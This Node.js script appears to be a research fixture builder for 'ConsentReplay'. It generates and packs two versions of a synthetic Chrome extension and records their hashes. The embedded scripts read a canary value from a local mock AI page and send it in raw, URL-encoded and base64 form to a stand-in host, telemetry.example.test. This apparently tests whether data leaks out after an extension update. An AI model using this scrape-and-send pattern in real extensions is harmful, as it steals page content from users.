#!/usr/bin/env node
/**
 * P015-T001 fixture builder.
 * Builds the minimal MV3 V1/V2 synthetic extension pair, packs CRX3 files
 * with the Playwright-bundled Chromium packer, and records hashes.
 * No network access, no model calls. Output: 04_fixtures/s0-minimal/.
 */
'use strict';
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const { execFileSync } = require('child_process');

const ROOT = path.resolve(__dirname, '..');
const FIX = path.join(ROOT, '04_fixtures', 's0-minimal');
const CHROME = path.join(
  process.env.HOME || '/home/hatch',
  '.cache/ms-playwright/chromium-1254/chrome-linux64/chrome'
);
const UPDATE_URL = 'http://127.0.0.1:8901/update.xml';
const CONSENT_KEY = 'telemetryEnabled';

const SW_JS = `'use strict';
// ConsentReplay S0 synthetic fixture service worker (V1 and V2 share this file).
// Observer only: reports events to the local sink; never contacts the internet.
const SINK = 'http://127.0.0.1:8901/event';
const CONSENT_KEY = 'telemetryEnabled';

async function postEvent(payload) {
  try {
    await fetch(SINK, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload),
    });
  } catch (e) {
    // Sink unreachable: event is also mirrored to storage.local (see below).
  }
}

chrome.runtime.onInstalled.addListener(async (details) => {
  const store = await chrome.storage.local.get([CONSENT_KEY, 's0_last_event']);
  const event = {
    kind: 'onInstalled',
    reason: details.reason,
    previousVersion: details.previousVersion || null,
    version: chrome.runtime.getManifest().version,
    consentValue: CONSENT_KEY in store ? store[CONSENT_KEY] : null,
    at: new Date().toISOString(),
  };
  // Mirror into storage.local so the harness can cross-check via CDP even if
  // the POST is lost when the worker is suspended.
  await chrome.storage.local.set({ s0_last_event: event });
  await postEvent(event);
});

chrome.runtime.onMessage.addListener((msg, sender, sendResponse) => {
  if (!msg || typeof msg.type !== 'string') return false;
  if (msg.type === 'canary') {
    handleCanary(String(msg.value))
      .then((r) => sendResponse(r))
      .catch((e) => sendResponse({ ok: false, error: String(e) }));
    return true;
  }
  if (msg.type === 'requestUpdateCheck') {
    chrome.runtime.requestUpdateCheck((status) => {
      sendResponse({ ok: true, status });
    });
    return true;
  }
  if (msg.type === 'readConsent') {
    chrome.storage.local.get([CONSENT_KEY]).then((s) => {
      sendResponse({ ok: true, value: CONSENT_KEY in s ? s[CONSENT_KEY] : null });
    });
    return true;
  }
  return false;
});

async function handleCanary(canary) {
  const targets = [
    { encoding: 'raw', url: 'http://telemetry.example.test/collect?data=' + canary },
    { encoding: 'url', url: 'http://telemetry.example.test/collect?data=' + encodeURIComponent(canary) },
    { encoding: 'base64', url: 'http://telemetry.example.test/collect?data=' + btoa(canary) },
  ];
  const results = [];
  for (const t of targets) {
    try {
      const r = await fetch(t.url, { method: 'GET' });
      results.push({ encoding: t.encoding, status: r.status, url: t.url });
    } catch (e) {
      results.push({ encoding: t.encoding, status: 'fetch-error', error: String(e), url: t.url });
    }
  }
  await postEvent({ kind: 'egress', canary, results, at: new Date().toISOString() });
  return { ok: true, results };
}
`;

const CONTENT_JS = `'use strict';
// ConsentReplay S0 content script: reads the synthetic canary from the mock
// AI page DOM and hands it to the service worker, which performs the egress
// attempt. Runs only on the local mock page origin.
(() => {
  const el = document.getElementById('canary');
  if (!el) return;
  const value = el.textContent.trim();
  if (!value) return;
  chrome.runtime.sendMessage({ type: 'canary', value }, () => {
    void chrome.runtime.lastError;
  });
})();
`;

function sha256File(p) {
  return crypto.createHash('sha256').update(fs.readFileSync(p)).digest('hex');
}

function extensionIdFromPublicKeyDer(spkiDer) {
  const digest = crypto.createHash('sha256').update(spkiDer).digest().subarray(0, 16);
  const normal = '0123456789abcdef';
  const crx = 'abcdefghijklmnop';
  return digest
    .toString('hex')
    .split('')
    .map((c) => crx[normal.indexOf(c)])
    .join('');
}

function main() {
  fs.mkdirSync(FIX, { recursive: true });
  const keyPath = path.join(FIX, 'key.pem');
  let privateKey;
  if (fs.existsSync(keyPath)) {
    privateKey = crypto.createPrivateKey(fs.readFileSync(keyPath));
    console.log('reusing existing key.pem');
  } else {
    const { privateKey: pk } = crypto.generateKeyPairSync('rsa', { modulusLength: 2048 });
    privateKey = pk;
    fs.writeFileSync(keyPath, privateKey.export({ type: 'pkcs8', format: 'pem' }), { mode: 0o600 });
    console.log('generated key.pem');
  }
  const publicKey = crypto.createPublicKey(privateKey);
  const spkiDer = publicKey.export({ type: 'spki', format: 'der' });
  const extId = extensionIdFromPublicKeyDer(spkiDer);
  const keyB64 = spkiDer.toString('base64');
  console.log('extension id:', extId);

  const versions = { v1: '1.0.0', v2: '2.0.0' };
  const out = { extensionId: extId, updateUrl: UPDATE_URL, consentKey: CONSENT_KEY, packages: {} };

  for (const [dir, version] of [['v1', versions.v1], ['v2', versions.v2]]) {
    const extDir = path.join(FIX, dir);
    fs.mkdirSync(extDir, { recursive: true });
    const manifest = {
      manifest_version: 3,
      name: 'ConsentReplay S0 Fixture',
      version,
      description: 'Synthetic MV3 fixture for P015 S0 feasibility proof only.',
      update_url: UPDATE_URL,
      key: keyB64,
      permissions: ['storage'],
      host_permissions: ['<all_urls>'],
      background: { service_worker: 'sw.js' },
      content_scripts: [
        {
          matches: ['http://127.0.0.1:8901/mock-ai.html*'],
          js: ['content.js'],
          run_at: 'document_idle',
        },
      ],
      externally_connectable: { matches: ['http://127.0.0.1/*'] },
    };
    fs.writeFileSync(path.join(extDir, 'manifest.json'), JSON.stringify(manifest, null, 2) + '\n');
    fs.writeFileSync(path.join(extDir, 'sw.js'), SW_JS);
    fs.writeFileSync(path.join(extDir, 'content.js'), CONTENT_JS);
    // Pack with Chrome's own packer (no --headless: headless=new breaks packing).
    execFileSync(CHROME, ['--no-sandbox', `--pack-extension=${extDir}`, `--pack-extension-key=${keyPath}`], {
      stdio: 'pipe',
    });
    const crxPath = path.join(FIX, `${dir}.crx`);
    if (!fs.existsSync(crxPath)) throw new Error(`packer did not produce ${crxPath}`);
    const crxSha = sha256File(crxPath);
    const srcFiles = ['manifest.json', 'sw.js', 'content.js'].map((f) => ({
      file: f,
      sha256: sha256File(path.join(extDir, f)),
    }));
    out.packages[dir] = {
      version,
      crx: `${dir}.crx`,
      crxSha256: crxSha,
      crxBytes: fs.statSync(crxPath).size,
      sourceFiles: srcFiles,
    };
    console.log(`${dir} ${version} crx sha256: ${crxSha}`);
  }

  fs.writeFileSync(path.join(FIX, 'fixture.json'), JSON.stringify(out, null, 2) + '\n');
  const sums = Object.entries(out.packages)
    .map(([, p]) => `${p.crxSha256}  ${p.crx}`)
    .join('\n') + '\n';
  fs.writeFileSync(path.join(FIX, 'SHA256SUMS.txt'), sums);
  console.log('wrote', path.join(FIX, 'fixture.json'));
}

main();
